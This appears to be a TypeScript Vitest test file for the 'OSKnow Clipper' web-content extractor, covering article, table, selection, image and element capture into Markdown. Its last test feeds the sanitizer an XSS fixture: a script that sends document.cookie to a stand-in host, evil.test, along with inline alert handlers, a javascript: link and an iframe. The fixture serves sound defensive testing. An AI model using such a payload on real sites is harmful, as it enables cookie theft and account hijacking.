import { captureContent } from '@/extractors/capture';
import { sanitizeHtml } from '@/extractors/sanitize';
import { JSDOM } from 'jsdom';
import { describe, expect, it } from 'vitest';

function createDom(html: string, url = 'https://docs.osknow.org/artigo-teste'): JSDOM {
  return new JSDOM(html, { url });
}

describe('OSKnow Clipper - Extratores de Conteúdo e Sanitização', () => {
  it('extrai Artigo via Readability com metadados completos', () => {
    const dom = createDom(`
      <!doctype html>
      <html>
        <head><title>Arquitetura Local-First — OSKnow</title></head>
        <body>
          <nav>Menu irrelevante</nav>
          <article>
            <h1>Arquitetura Local-First</h1>
            <p>Este artigo explica em detalhes como funciona a persistência offline em IndexedDB para capturas resilientes e sincronização posterior com o servidor.</p>
            <p>Além disso, garante que nenhuma nota seja perdida mesmo quando a conexão cai durante o trabalho de pesquisa.</p>
          </article>
        </body>
      </html>
    `);

    const result = captureContent({
      mode: 'article',
      doc: dom.window.document,
      win: dom.window as unknown as Window,
    });

    expect(result.metadata.mode).toBe('article');
    expect(result.metadata.domain).toBe('docs.osknow.org');
    expect(result.metadata.url).toBe('https://docs.osknow.org/artigo-teste');
    expect(result.metadata.title).toContain('Arquitetura Local-First');
    expect(Number.isNaN(Date.parse(result.metadata.capturedAt))).toBe(false);
    expect(result.markdown).toContain('persistência offline em IndexedDB');
  });

  it('usa fallback seguro quando página não possui artigo identificável', () => {
    const dom = createDom(`
      <!doctype html>
      <html>
        <head><title>Dashboard Canvas</title></head>
        <body><canvas width="300" height="150"></canvas></body>
      </html>
    `);

    const result = captureContent({
      mode: 'article',
      doc: dom.window.document,
      win: dom.window as unknown as Window,
    });

    expect(result.usedFallback).toBe(true);
    expect(result.metadata.title).toBe('Dashboard Canvas');
    expect(result.markdown).toBe('');
  });

  it('extrai Tabela em Markdown tabular limpo', () => {
    const dom = createDom(`
      <!doctype html>
      <html>
        <head><title>Comparativo</title></head>
        <body>
          <table>
            <thead><tr><th>Recurso</th><th>Status</th></tr></thead>
            <tbody>
              <tr><td>Chrome MV3</td><td>Ativo</td></tr>
              <tr><td>Firefox MV3</td><td>Ativo</td></tr>
            </tbody>
          </table>
        </body>
      </html>
    `);

    const result = captureContent({
      mode: 'table',
      doc: dom.window.document,
      win: dom.window as unknown as Window,
    });

    expect(result.metadata.mode).toBe('table');
    expect(result.markdown).toContain('| Recurso | Status |');
    expect(result.markdown).toContain('| --- | --- |');
    expect(result.markdown).toContain('| Chrome MV3 | Ativo |');
  });

  it('extrai Trecho Selecionado a partir de window.getSelection()', () => {
    const dom = createDom(`
      <!doctype html>
      <html>
        <head><title>Seleção</title></head>
        <body>
          <p id="alvo">Trecho importante selecionado pelo pesquisador.</p>
          <p>Outro parágrafo não selecionado.</p>
        </body>
      </html>
    `);

    const doc = dom.window.document;
    const range = doc.createRange();
    const target = doc.getElementById('alvo');
    if (!target) throw new Error('Elemento alvo ausente');
    range.selectNodeContents(target);
    const selection = dom.window.getSelection();
    selection?.removeAllRanges();
    selection?.addRange(range);

    const result = captureContent({
      mode: 'selection',
      doc,
      win: dom.window as unknown as Window,
    });

    expect(result.metadata.mode).toBe('selection');
    expect(result.markdown).toContain('Trecho importante selecionado');
    expect(result.markdown).not.toContain('Outro parágrafo');
  });

  it('extrai Imagem com src absoluto, alt, dimensões e legenda', () => {
    const dom = createDom(`
      <!doctype html>
      <html>
        <head><title>Galeria</title></head>
        <body>
          <figure>
            <img src="/assets/diagrama.png" alt="Diagrama de Rede" width="800" height="600" />
            <figcaption>Fluxo de captura offline</figcaption>
          </figure>
        </body>
      </html>
    `);

    const result = captureContent({
      mode: 'image',
      doc: dom.window.document,
      win: dom.window as unknown as Window,
    });

    expect(result.metadata.mode).toBe('image');
    expect(result.markdown).toContain(
      '![Diagrama de Rede](https://docs.osknow.org/assets/diagrama.png)',
    );
    expect(result.markdown).toContain('Fluxo de captura offline');
    expect(result.markdown).toContain('800x600');
  });

  it('extrai Elemento Específico e Página Completa', () => {
    const dom = createDom(`
      <!doctype html>
      <html>
        <head><title>Página Completa</title></head>
        <body>
          <header>Cabeçalho</header>
          <section id="nota-especifica"><h2>Seção Alvo</h2><p>Conteúdo específico.</p></section>
        </body>
      </html>
    `);

    const elementRes = captureContent({
      mode: 'element',
      selector: '#nota-especifica',
      doc: dom.window.document,
      win: dom.window as unknown as Window,
    });
    expect(elementRes.markdown).toContain('Seção Alvo');
    expect(elementRes.markdown).not.toContain('Cabeçalho');

    const fullRes = captureContent({
      mode: 'full_page',
      doc: dom.window.document,
      win: dom.window as unknown as Window,
    });
    expect(fullRes.markdown).toContain('Cabeçalho');
    expect(fullRes.markdown).toContain('Conteúdo específico.');
  });

  it('remove scripts, handlers inline, iframes e javascript: URIs na sanitização', () => {
    const dom = createDom('<!doctype html><html><body></body></html>');
    const dirty = `
      <div>
        <p onclick="alert(1)">Texto legítimo</p>
        <script>fetch('https://evil.test/?c=' + document.cookie)</script>
        <img src="x" onerror="alert('xss')" />
        <a href="javascript:alert(2)">Link malicioso</a>
        <iframe src="https://evil.test/frame"></iframe>
      </div>
    `;

    const clean = sanitizeHtml(dirty, dom.window as unknown as Window);

    expect(clean).toContain('Texto legítimo');
    expect(clean).not.toContain('<script');
    expect(clean).not.toContain('onerror');
    expect(clean).not.toContain('onclick');
    expect(clean).not.toContain('javascript:');
    expect(clean).not.toContain('<iframe');
  });
});
